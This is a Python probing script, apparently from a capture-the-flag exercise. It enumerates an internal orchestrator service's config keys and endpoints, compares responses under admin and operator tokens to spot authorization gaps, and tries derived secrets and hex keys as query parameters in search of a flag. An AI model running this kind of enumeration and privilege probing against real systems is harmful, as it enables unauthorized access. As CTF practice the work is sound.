import sys,time,json
sys.path.insert(0,'/home/thinh/ctf/bypassctf/scratch/72')
from probe_client import probe, token
ADMIN=open('/home/thinh/ctf/bypassctf/scratch/72/admin_token.txt').read().strip()
OP=token("operator")
def inner(b):
    try:
        j=json.loads(b); return j.get("status"), (j.get("body") or "")[:200], j.get("error","")[:120]
    except Exception:
        return None, b[:200], ""
print("=== /config/<key> dynamic tests (operator) ===", flush=True)
for key in ["flag","room","decisions","backoffice","admin","legacy_flag","real_flag","sign_key_part","instance_seed","debug_asset","secret","service","note","version","all","full","env","keys"]:
    st,b=probe("http://orchestrator:9000/config/"+key, OP)
    ist,body,err=inner(b)
    if not (ist==404 and "Not Found" in body):
        print("CFG HIT",key,ist,body[:150],err,flush=True)
    time.sleep(0.7)
print("=== admin vs operator on top orchestrator paths ===", flush=True)
for p in ["/room","/decisions","/backoffice","/admin","/flag","/api/flag","/api/room","/api/decisions","/api/backoffice","/api/admin","/api/invite/accept","/invite/accept","/config","/health","/room/flag","/decisions/flag","/backoffice/flag"]:
    sta,ba=probe("http://orchestrator:9000"+p, ADMIN); ia=inner(ba)
    time.sleep(0.5)
    sto,bo=probe("http://orchestrator:9000"+p, OP); io=inner(bo)
    same = (ia==io)
    if not same:
        print("DIFF",p,"ADMIN",ia,"OP",io,flush=True)
    else:
        print("same",p,ia[0],flush=True)
    time.sleep(0.5)
print("=== /config query param keys ===", flush=True)
DERIVED="6dc2aeaad03c5734b1fcd70728a68c120a2c1d3a5b14dfba5714be325434fb79"
DEFSEC="88ba75c2c7def080307f3cdbb09e9845e0cac6469055f17c"
qs=[f"/config?key={DERIVED}",f"/config?secret={DERIVED}",f"/config?token={DERIVED}",f"/config?apikey={DERIVED}",f"/config?admin={DERIVED}",f"/config?invite_secret={DERIVED}",f"/config?key={DEFSEC}",f"/config?secret={DEFSEC}",f"/config?token={DEFSEC}",f"/config?signing_key={DEFSEC}",f"/config?key=renderer-preview-seed",f"/config?key=c33cf4a323e5043fd359e84015fa9fa3"]
for q in qs:
    st,b=probe("http://orchestrator:9000"+q, OP); i=inner(b)
    if i[1] and "legacy_flag" in i[1]:
        # show whether response differs from baseline length/fields
        print("CFGQ",q,"status",i[0],"len",len(b),"has_legacy",True,"body_tail",i[1][-80:],flush=True)
    else:
        print("CFGQ DIFF",q,i,flush=True)
    time.sleep(0.7)
print("DONE")
